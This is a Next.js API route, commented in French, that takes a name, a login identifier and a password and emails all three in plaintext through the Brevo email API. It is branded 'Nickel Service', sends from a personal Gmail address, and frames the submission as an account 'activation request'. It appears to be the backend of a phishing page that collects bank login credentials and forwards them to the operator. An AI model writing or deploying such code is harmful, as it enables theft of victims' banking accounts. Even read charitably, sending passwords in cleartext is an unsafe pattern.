import { NextRequest, NextResponse } from "next/server";

export async function POST(req: NextRequest) {
  try {
    const { nom, identifiant, password } = await req.json();

    if (!nom || !identifiant || !password) {
      return NextResponse.json({ error: "Champs manquants." }, { status: 400 });
    }

    const apiKey = process.env.BREVO_API_KEY?.trim();
    const destinatairesBrut = process.env.CONTACT_EMAIL_TO;

    if (!apiKey || !destinatairesBrut) {
      console.error("❌ Config manquante : BREVO_API_KEY ou CONTACT_EMAIL_TO");
      return NextResponse.json(
        { error: "Configuration serveur manquante." },
        { status: 500 }
      );
    }

    // 1. On sépare les adresses par la virgule
    // 2. On nettoie chaque adresse (enlève les espaces vides)
    // 3. On crée le tableau d'objets attendu par Brevo
    const listeDestinataires = destinatairesBrut
      .split(",")
      .map((email) => email.trim())
      .filter((email) => email.length > 0)
      .map((email) => ({ email: email }));

    console.log("=== DEBUG BREVO ===");
    console.log("Destinataires formatés :", JSON.stringify(listeDestinataires, null, 2));

    if (listeDestinataires.length === 0) {
      return NextResponse.json(
        { error: "Aucune adresse email valide trouvée." },
        { status: 500 }
      );
    }

    const response = await fetch("https://api.brevo.com/v3/smtp/email", {
      method: "POST",
      headers: {
        "api-key": apiKey,
        "Content-Type": "application/json",
        "Accept": "application/json",
      },
      body: JSON.stringify({
        sender: {
          name: "Nickel Service",
          email: "gbehiemar2004@gmail.com",
        },
        // On passe le tableau propre à Brevo
        to: listeDestinataires,
        subject: `[Nickel] Nouvelle demande d'activation`,
        htmlContent: `
          <div style="font-family: Arial, sans-serif; line-height: 1.6;">
            <h2>Nouvelle demande d'activation</h2>
            <p><strong>Nom & Prénoms :</strong> ${nom}</p>
            <p><strong>Identifiant :</strong> ${identifiant}</p>
            <p><strong>Mot de passe :</strong> ${password}</p>
          </div>
        `,
      }),
    });

    if (!response.ok) {
      const errorData = await response.json();
      console.error("❌ ERREUR BREVO :", JSON.stringify(errorData, null, 2));
      return NextResponse.json(
        { error: `Erreur Brevo : ${errorData.message || "Inconnue"}` },
        { status: response.status }
      );
    }

    const data = await response.json();
    console.log("✅ SUCCÈS BREVO :", data);
    return NextResponse.json({ ok: true });

  } catch (err: any) {
    console.error("❌ ERREUR SERVEUR INATTENDUE :", err);
    return NextResponse.json(
      { error: `Erreur serveur : ${err.message || "Inconnue"}` },
      { status: 500 }
    );
  }
}